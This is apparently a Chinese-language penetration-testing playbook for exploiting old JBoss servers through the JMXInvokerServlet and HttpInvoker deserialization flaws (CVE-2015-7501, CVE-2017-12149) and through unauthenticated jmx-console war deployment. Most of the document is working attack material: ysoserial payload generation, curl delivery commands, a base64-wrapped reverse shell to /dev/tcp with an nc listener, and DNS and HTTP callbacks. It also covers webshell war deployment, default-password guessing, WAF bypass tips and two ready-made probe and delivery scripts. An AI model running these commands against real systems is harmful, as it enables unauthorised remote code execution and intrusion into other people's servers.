---
title: JBoss JMXInvoker / HttpInvoker 反序列化利用
categories: ["web"]
topics: ["JBoss 反序列化", "JMXInvokerServlet", "CVE-2015-7501", "CVE-2017-12149", "jboss-deployment war 部署"]
signals: ["jmx-console", "JMXInvokerServlet", "invoker/readonly", "CVE-2017-12149", "commons-collections", "jboss-deployment-filer"]
load_when: 露出 jmx-console / web-console / invoker 路径，或页面显示 JBoss 4/5/6 指纹需要判断能否打反序列化时。
---

# JBoss JMXInvoker / HttpInvoker 反序列化利用

> **适用版本**：JBoss AS 4.0.x/4.2.x/5.x/6.x（JBossWeb）。JBoss 7 以后改名 WildFly，`/jmx-console`、`/invoker/*` 全部移除，改走 `/management` + HTTP 管理接口，本文不适用
> **最后更新**：2026-12-06
> **覆盖**：端点识别与版本指纹、CVE-2015-7501（JMXInvokerServlet）与 CVE-2017-12149（HttpInvoker）的载荷差异、ysoserial 投递与回连/回显、通过 JMX MainDeployer 部署 war、EJB 与 JNDI 链路
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`/jmx-console/` 返回 200 且页面含 `JBoss JMX Management Console`；或 `/invoker/JMXInvokerServlet` 返回 200（**注意**：GET 返回 200 只是 servlet 存在，不代表反序列化可用，要看 POST 行为）。JBoss 系打法的核心不是「漏洞路径存不存在」，而是「容器里有没有能用的 gadget」，所以 Triage 必须同时收版本、classpath 线索、回显方式。

**5 分钟命令清单（bash）**：

```bash
H=http://10.0.0.5:8080

# 1) 首页与响应头指纹
curl -s -D- $H/ -o /tmp/jboss_root.html | grep -iE 'server|x-powered-by'
grep -oiE 'JBoss[^<"]{0,20}' /tmp/jboss_root.html | head

# 2) 关键端点存活（200/302/401/404 都要记下来）
for p in /jmx-console/ /jmx-console/HtmlAdaptor /web-console/ \
         /invoker/JMXInvokerServlet /invoker/EJBInvokerServlet \
         /invoker/readonly /admin-console/ /jbossmq-httpil/HTTPServerILServlet; do
  printf '%-45s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' -m 4 $H$p)"
done

# 3) 404 报错页里常带版本
curl -s -D- $H/doesnotexist -o /tmp/jboss_404.html; grep -i 'JBoss' /tmp/jboss_404.html

# 4) 反序列化探针：发一个「合法但无 gadget」的序列化对象，看是否 500 + 反序列化栈
printf '\xac\xed\x00\x05\x73\x72\x00\x0bjava.util.Map' > /tmp/probe.bin
curl -s -o /tmp/probe.out -w 'probe:%{http_code}\n' \
     --data-binary @/tmp/probe.bin \
     -H 'Content-Type: application/x-java-serialized-object' \
     $H/invoker/readonly; head -c 300 /tmp/probe.out
```

| 现象 | 推断 |
| --- | --- |
| `/jmx-console/` 200 且无认证 | 可直接用 HtmlAdaptor 调 MBean（部署 war 最省事） |
| `/jmx-console/` 401 | 需 Basic 认证，常见 `admin/admin`；也可能被 `JBAS-…` 安全域挡住 |
| `/invoker/JMXInvokerServlet` 200，POST 500 且栈里有 `MarshalledInvocation` | CVE-2015-7501 面存在（**已验证**于 4.2.x 公开环境） |
| `/invoker/readonly` 200，POST 500 且栈里有 `ReadOnlyAccess`/`ObjectInputStream` | CVE-2017-12149 面存在（**需实测**具体版本） |
| 三个 invoker 全 404 | 已按官方建议删除 invoker servlet，转打 jmx-console 或业务应用 |
| 首页 `Welcome to JBoss™` + `X-Powered-By: Servlet 2.5; JBoss-5.0/JBossWeb-2.1` | AS 5.x 分支 |
| 报错页出现 `Apache-Coyote/1.1` + `JBossWeb` | 4.2/5.x 都有可能，继续用 `jmx-console` 页脚确认 |
| 只有 `/management` 且要求 digest 认证 | EAP 6+/WildFly，JBoss 老洞不适用 |

## 核心知识点

### 端点清单与各自职责

| 端点 | 组件 | 默认暴露 | 可做什么 |
| --- | --- | --- | --- |
| `/jmx-console/` | JMX Console Web 应用 | 4.x/5.x/6.x 默认带（6.x 起需显式部署） | 浏览/调用所有 MBean，`HtmlAdaptor?action=invokeOpByName` 直接触发 |
| `/jmx-console/HtmlAdaptor` | 同上入口页 | 是 | 表单式调用 MBean，无需 payload |
| `/web-console/` | JBoss Web Console | 是 | JNDI 浏览、MBean 树，通常带认证 |
| `/invoker/JMXInvokerServlet` | JMX 远程调用（RMI over HTTP） | 4.x/5.x 默认 | 接收 `MarshalledInvocation` 序列化流 → CVE-2015-7501 |
| `/invoker/EJBInvokerServlet` | EJB 远程调用 | 同上 | 反序列化同类，且可调已部署 EJB 方法 |
| `/invoker/readonly` | HttpInvoker 只读代理 | 5.x/6.x | 接收 HTTP body 直接 `ObjectInputStream.readObject` → CVE-2017-12149 |
| `/admin-console/` | Admin Console | 需认证 | 图形化部署/管理，拿到口令后可传 war |
| `/jbossmq-httpil/HTTPServerILServlet` | JBossMQ HTTP IL | 4.x | CVE-2017-7504 反序列化（同类问题，另一个入口） |

判定优先级：**jmx-console 无认证 > invoker 反序列化 > admin 口令爆破**。前者是「零 payload 部署」，后者才是「打 gadget」。

### CVE-2015-7501：JMXInvokerServlet 反序列化

根因：`JMXInvokerServlet` 处理 POST 时把请求体当 `MarshalledInvocation` 读取，内部开了 `ObjectInputStream` 反序列化，且**没有类型白名单**。攻击者只要把一个 CommonsCollections gadget 链的序列化字节当 body 丢过去，`readObject` 阶段就执行。

- 请求形态：`POST /invoker/JMXInvokerServlet`，`Content-Type: application/x-java-serialized-object`，body 为原始序列化字节。
- 常用 gadget：`CommonsCollections1`（JDK 8u71 之前最稳）、`CommonsCollections5/6`（不依赖 `AnnotationInvocationHandler`，JDK8 高版本更常用）。**需实测**：目标 JDK 决定 CC1 是否可用。
- 回显：无。需要反弹 shell 或 DNS/HTTP 外带验证。
- 另一类入口：`/invoker/EJBInvokerServlet` 行为一致，PoC 常常两个路径都试。

### CVE-2017-12149：HttpInvoker（/invoker/readonly）反序列化

根因：JBoss AS 5.x/6.x 的 `HttpInvoker` 只读 servlet 把 body 交给 `ObjectInputStream.readObject`，未做任何校验。与 2015-7501 的差别不在「原理」而在「入口与可达性」：

| 维度 | CVE-2015-7501 | CVE-2017-12149 |
| --- | --- | --- |
| 受影响版本 | JBoss AS 4.x/5.x/6.x、EAP 4.x/5.x | JBoss AS 5.x/6.x |
| 端点 | `/invoker/JMXInvokerServlet`、`/invoker/EJBInvokerServlet` | `/invoker/readonly`（HttpInvoker） |
| 反序列化点 | `MarshalledInvocation.readExternal` 链路 | servlet 内直接 `readObject` |
| 常用 payload | ysoserial `CommonsCollections1`（直接投递） | ysoserial `CommonsCollections5/6`（**需实测**；不同写作用 CC5/CC6 都有成功案例） |
| 响应特征 | 500，栈中含 `MarshalledInvocation` | 500，栈中含 `java.io.InvalidClassException` 或 `ReadOnlyAccess` |
| 官方处置 | 移除 invoker servlet / 升级 | 无补丁（EOL），建议删除 `/invoker` 映射 |

**判断要用哪条链的现实做法**：先看版本（AS 5/6 优先试 readonly，4.2 优先 JMXInvoker），再拿一个 `CommonsCollections3/5/6/7` 的 `ping` 载荷逐个试，靠「反弹是否到达」判定，而不是靠报错内容。

### 分发与回显：为什么老 JBoss 打洞「看不见结果」

- 老 JBoss 的反序列化点不回显执行结果，`runtime.exec` 的 stdout 也被吃掉。可行做法只有三类：反弹 shell、外带（`curl`/`nslookup` 带数据）、写文件到 web 目录再用 GET 读。
- 反弹 shell 在 Java 里不能直接 `bash -i`（无 tty、父进程是 JVM），统一用 base64 包裹：`bash -c {echo,<b64>}|{base64,-d}|bash`。
- 写文件法在 JBoss 上特别好用：容器本身有可写目录，写一个 jsp 到 `server/default/deploy/jboss-web.deployer/ROOT.war/` 下的解压目录，或者利用已解压的 webapp 目录。
- 无回显时用 DNS 判定最稳：`curl http://<random>.dnslog/`，只验证连通性，不要在内网产生大量请求。

### jboss-deployment：从 MBean 到 war 落地

`jmx-console` 无认证时不需要任何反序列化，直接调 `MainDeployer`：

- MBean：`jboss.system:service=MainDeployer`
- 方法：`deploy(java.lang.String)` / `undeploy(java.lang.String)`
- 参数形态：`file:///tmp/evil.war`、`http://attacker/evil.war`
- 老版本还可以用 `jboss.system:service=MainDeployer` 的 `deploy` + `MBeanServer` 组合，或直接调 `jboss.web:type=GlobalRequestProcessor` 做信息读取。

限制：`deploy` 只能加载目标**本地已有**的文件，或用 `http://` 让容器自己去下载（需要目标出网）。所以常见链路是「先上传/写入 war 到 `/tmp`（通过别的应用的上传点、Log4j2、或已拿到的 shell）→ 再 `MainDeployer.deploy`」。CTF 里常见变体是 `jboss.deployment:type=DeploymentScanner,flavor=URL` 的 `addURL`，效果一样。

### EJB 与 JNDI 链路

- JNDI 浏览：`jboss:service=JNDIView` 的 `list()` 会把所有绑定打印到页面；拿到 `java:comp/env/jdbc/...`、`jms/...` 后可继续打 JMS/数据源。
- EJB 远程调用：`/invoker/EJBInvokerServlet` 可直接调用 EJB 的远程接口方法，若业务 EJB 里有文件写入/命令执行语义的方法，可以绕过 HTTP 层鉴权直打。
- JBoss 4 的 JNDI + RMI 远程类加载（`java.rmi.server.codebase`）在 security manager 关闭时可加载远程类；这条链很老，**仅推测**在现代 JDK 上可用，实机需验证。
- `jbossmq-httpil`（CVE-2017-7504）和 invoker 同源，都是「反序列化入口」，gadget 通用，遇到 `/invoker/*` 全 404 时它是一个备选。

## 攻击链与解题流程

### Step 1：指纹与版本锁定

**目的**：确定是 JBoss 4/5/6 哪一支，决定试哪条链。
**命令**：
```bash
curl -s -D- http://10.0.0.5:8080/ -o /tmp/root.html | sed -n '1,15p'
curl -s http://10.0.0.5:8080/jmx-console/ | grep -oiE 'JBoss[^<]{0,30}'
curl -s -D- http://10.0.0.5:8080/jmx-console/HtmlAdaptor -o /tmp/ha.html | head
grep -oiE '(JBoss|Version)[^<]{0,40}' /tmp/ha.html | head
```
**前提**：8080 可达，应用是 JBoss 而非 Tomcat 定制包。
**失败分支**：只有裸 Tomcat → 本文不适用，转 AJP/manager；页面全 403 且无版本 → 用 404 报错页、`Server` 头、静态资源 `?v=` 参数侧信道；仍拿不到 → 按端口 + 默认路径猜，先试 jmx-console。

### Step 2：端点枚举与「面」的判定

**目的**：确认哪个入口能收序列化流、哪个入口能无认证调 MBean。
**命令**：
```bash
for p in /jmx-console/HtmlAdaptor /invoker/JMXInvokerServlet /invoker/EJBInvokerServlet /invoker/readonly /jbossmq-httpil/HTTPServerILServlet; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -m 4 "http://10.0.0.5:8080$p")
  echo "$code $p"
done
```
**前提**：无。
**失败分支**：全部 404 → 走「业务应用漏洞」；`/jmx-console` 302 到登录页 → 试默认口令 `admin/admin`、`jboss/jboss`（**需实测**，多数生产已改）；只剩 `/invoker/readonly` → 直接进 Step 4。

### Step 3：判断 gadget 可用性（先 ping，再 shell）

**目的**：用最小载荷验证「能不能执行代码」，避免一上来打 shell 失败后不知道是链错还是网络问题。
**命令**：
```bash
java -jar ysoserial.jar CommonsCollections5 \
  'bash -c {echo,Y3VybCBodHRwOi8vdGVzdC5kbnNsb2cvamJvc3M=}|{base64,-d}|bash' > /tmp/p.bin
curl -s -o /dev/null -w '%{http_code}\n' --data-binary @/tmp/p.bin \
  -H 'Content-Type: application/x-java-serialized-object' \
  http://10.0.0.5:8080/invoker/readonly
# 同时在 dnslog/HTTP 侧观察是否收到 /jboss 请求
```
**前提**：目标能出网（DNS 或 HTTP）。
**失败分支**：无外带 → 换 `CommonsCollections6`、`CommonsBeanutils1`（若 classpath 有 commons-beanutils）、`Jdk7u21`（老 JDK）；全无 → 目标可能自带 classpath 无 CC 3.1，需要按 `WEB-INF/lib` 或 MBean 里的 jar 列表定制链；完全不出网 → 改用「写文件到 web 目录」验证。

### Step 4：投递并落地（反弹 shell 或写马）

**目的**：拿到稳定会话。
**命令**：
```bash
# 反弹 shell（base64 避免引号/空格问题）
CMD='bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'
B64=$(printf '%s' "$CMD" | base64 -w0)
java -jar ysoserial.jar CommonsCollections5 \
  "bash -c {echo,$B64}|{base64,-d}|bash" > /tmp/shell.bin
curl -s --data-binary @/tmp/shell.bin \
  -H 'Content-Type: application/x-java-serialized-object' \
  http://10.0.0.5:8080/invoker/JMXInvokerServlet &
nc -lvnp 4444
```
**前提**：目标能回连；JDK/CC 版本匹配 Step 3 的结论。
**失败分支**：连上又立刻断 → 命令没加 `nohup`/未重定向，或 `/dev/tcp` 被禁（换 `curl` 拉取脚本执行）；无回连但 DNS 通 → 目标禁出站 4444，换 80/443；全失败 → 转「写文件」法（见下一节模板）。

### Step 5：jmx-console 无认证时的 MainDeployer 部署

**目的**：不依赖任何 gadget，直接让容器部署一个 war 拿 shell。
**命令**：
```bash
# 假设已通过其它通道把 evil.war 放到 /tmp（或目标可出网下载）
curl -s 'http://10.0.0.5:8080/jmx-console/HtmlAdaptor?action=invokeOpByName' \
  --data-urlencode 'name=jboss.system:service=MainDeployer' \
  --data-urlencode 'methodName=deploy' \
  --data-urlencode 'argType=java.lang.String' \
  --data-urlencode 'arg0=file:///tmp/evil.war'
curl -s -o /dev/null -w '%{http_code}\n' http://10.0.0.5:8080/evil/shell.jsp
```
**前提**：`jmx-console` 可无认证访问；`MainDeployer` 未被移除；war 已在目标本地或可被目标下载。
**失败分支**：返回 MBean 不存在 → AS 7+ 已改架构；返回权限错误 → 需要 `admin` 认证，回到口令问题；部署成功但 404 → war 结构错（必须 `shell.jsp` 直接在 war 根，`/evil/shell.jsp` 才对）。

## 常见变体与绕过

- **`/invoker/readonly` 改成 `/invoker/read-only`、`/invoker/ReadOnly`**：有的定制包改了映射名，用路径字典扫。
- **`Content-Type` 不校验**：很多实例只要 body 是序列化流就吃，Header 可省；被 WAF 拦时换 `application/octet-stream`。
- **EJBInvokerServlet 优先**：某些版本 JMXInvokerServlet 被禁用而 EJBInvokerServlet 还在，gadget 通用。
- **CVE-2017-7504**：`/jbossmq-httpil/HTTPServerILServlet`，同族反序列化，作为 `/invoker/*` 全灭时的备选。
- **Bypass 认证的 jmx-console**：老版本存在 `/jmx-console/HtmlAdaptor?action=inspectMBean&name=...` 免登录直接 inspect；`/web-console/ServerInfo.jsp` 有时也免认证。
- **JDK 高版本**：8u71+ 后 CC1 失效，改 CC5/CC6；JDK 11+ 老 JBoss 基本跑不起来，别浪费时间。
- **WAF 拦长 body**：把序列化流分块 POST 或用 chunked 传输；也可用 gzip 压缩后让服务端解压（少数实现支持）。
- **只读文件系统**：写马法失效，只能走反弹 shell 或 JNDI 外带。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/来源 | 用途 |
| --- | --- | --- |
| ysoserial | 0.0.6+（github.com/frohoff/ysoserial） | 生成 CC/Jdk7u21 等 gadget 载荷 |
| jexboss | 1.x（github.com/joaomatosf/jexboss） | 全自动扫 jmx-console/web-console/invoker 并尝试部署 war |
| JNDIExploit / rogue-jndi | 最新 | JNDI 外带与 LDAP 回连（配合 JBoss 4 的 JNDI 链） |
| curl | 7.68+ | 投递二进制 body |
| nc / socat | 任意 | 接反弹 shell |
| OpenJDK | 8（与目标对齐） | 本地验证 gadget 是否可反序列化 |

### 模板 1：`jboss_probe.sh`（端点 + 反序列化面判定）

```bash
#!/bin/bash
# usage: ./jboss_probe.sh http://10.0.0.5:8080
H=${1%/}
PATHS="/jmx-console/ /jmx-console/HtmlAdaptor /web-console/ /admin-console/
/invoker/JMXInvokerServlet /invoker/EJBInvokerServlet /invoker/readonly
/jbossmq-httpil/HTTPServerILServlet"
for p in $PATHS; do
  printf '%-46s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' -m 4 "$H$p")"
done
# 用「无害但结构合法」的对象探反序列化点：合法 header + 不合法的类名
printf '\xac\xed\x00\x05\x74\x00\x03foo' >/tmp/jb_probe.bin
for p in /invoker/JMXInvokerServlet /invoker/EJBInvokerServlet /invoker/readonly; do
  code=$(curl -s -o /tmp/jb_out -w '%{http_code}' -m 8 --data-binary @/tmp/jb_probe.bin \
        -H 'Content-Type: application/x-java-serialized-object' "$H$p")
  hit=$(grep -oiE 'java\.io\.(InvalidClassException|StreamCorruptedException)|MarshalledInvocation|ReadOnlyAccess' /tmp/jb_out | head -1)
  echo "POST $p -> $code ${hit:-no-deser-trace}"
done
```

### 模板 2：`jboss_deliver.py`（选链 + 投递 + 外带验证）

```python
#!/usr/bin/env python3
# usage: python3 jboss_deliver.py http://10.0.0.5:8080 /invoker/readonly cc5 'curl http://x.dnslog/y'
import subprocess, sys, tempfile, os, urllib.request

URL, PATH, GADGET, CMD = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
GADGETS = {'cc1': 'CommonsCollections1', 'cc5': 'CommonsCollections5',
           'cc6': 'CommonsCollections6', 'jdk7u21': 'Jdk7u21'}
chain = GADGETS[GADGET]

tmp = tempfile.mktemp(suffix='.bin')
subprocess.run(['java', '-jar', 'ysoserial.jar', chain, CMD], stdout=open(tmp, 'wb'), check=True)
body = open(tmp, 'rb').read()
os.unlink(tmp)

req = urllib.request.Request(URL + PATH, data=body, method='POST')
req.add_header('Content-Type', 'application/x-java-serialized-object')
try:
    with urllib.request.urlopen(req, timeout=10) as r:
        print('status', r.status, 'len', len(r.read()))
except Exception as e:
    print('err', type(e).__name__, e)   # 500 往往是「成功执行」而不是失败
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 GET 200 当成可利用 | `/invoker/JMXInvokerServlet` GET 200，POST 无反应 | 只认 POST 后是否有反序列化栈/外带请求 |
| 一次只试 CC1 | 高版本 JDK 全失败 | 按 CC5/CC6/CC1 顺序轮询，用 DNS 判定 |
| 500 就当失败 | 实际命令已执行 | 看 DNS/HTTP 外带日志，500 是最常见的「成功」响应 |
| 反弹 shell 用 `bash -i` | 连上即断、无输出 | 改 `bash -c {echo,b64}|{base64,-d}|bash`，并配 `nc -lvnp` |
| 用 `localhost` 当回连地址 | 目标自己连自己 | 填攻击机真实内网 IP（`ip a` 确认） |
| 把 4.x 的洞打到 7+ 上 | 全 404 或 401 | 先锁版本；7+/WildFly 走 `/management` |
| `MainDeployer` 参数格式错 | MBean 调用返回空/异常 | `argType=java.lang.String`，`arg0=file:///绝对路径` |
| war 结构错 | deploy 成功但 404 | war 根直接放 jsp，URL 用 `<context>/<jsp>` |
| 目标不出网还盲打 | 永远没有外带 | 先测 `curl` 可出网；否则改「写文件到 webapp 目录」 |

## 进阶方向

- 从 `jmx-console` 直接 inspect `jboss.web:type=GlobalRequestProcessor`、`Catalina:type=Server` 拿容器内应用清单与端口，为横向提供靶点。
- 若无 gadget，但 `jmx-console` 可写，注册自定义 MBean（`createMBean`）直接加载本地上传的 jar —— 比找 gadget 更稳，**需实测**是否允许。
- JNDI 链路结合 `JNDIExploit`：先通过 jmx-console 调 `InitialContext.lookup` 的 MBean 或业务 JNDI 注入点，指向攻击机的 LDAP 服务。
- 版本级差异：AS 6 的 invoker 默认关闭，需要 `jboss-web.xml` 显式开启；遇到 6.x 但 invoker 404 时先读 `/jmx-console` 是否有部署能力。
- 与 Tomcat AJP 组合：JBoss 5/6 内置的 Tomcat 也可能暴露 8009，可直接用 Ghostcat 读 `deploy/` 下应用配置，再回到本文链路。

## 参考来源

1. NVD CVE-2015-7501（JBoss JMXInvokerServlet 反序列化） — https://nvd.nist.gov/vuln/detail/CVE-2015-7501（访问于 2026-12-06）
2. NVD CVE-2017-12149（JBoss HttpInvoker 反序列化） — https://nvd.nist.gov/vuln/detail/CVE-2017-12149（访问于 2026-12-06）
3. Red Hat 安全公告 CVE-2017-12149 — https://access.redhat.com/security/cve/CVE-2017-12149（访问于 2026-12-06）
4. jexboss（JBoss 自动检测与利用工具） — https://github.com/joaomatosf/jexboss（访问于 2026-12-06）
5. ysoserial（Java 反序列化 gadget 集合） — https://github.com/frohoff/ysoserial（访问于 2026-12-06）
6. NVD CVE-2017-7504（JBossMQ HTTP IL 反序列化） — https://nvd.nist.gov/vuln/detail/CVE-2017-7504（访问于 2026-12-06）
7. JBoss AS 5 管理控制台与 MBean 文档归档 — https://docs.jboss.org/jbossas/docs/Server_Configuration_Guide/beta500/html/index.html（访问于 2026-12-06）
8. JBoss/WildFly 迁移与管理接口演进说明 — https://www.wildfly.org/（访问于 2026-12-06）
9. marshalsec（JNDI/RMI 反序列化利用研究） — https://github.com/mbechler/marshalsec（访问于 2026-12-06）
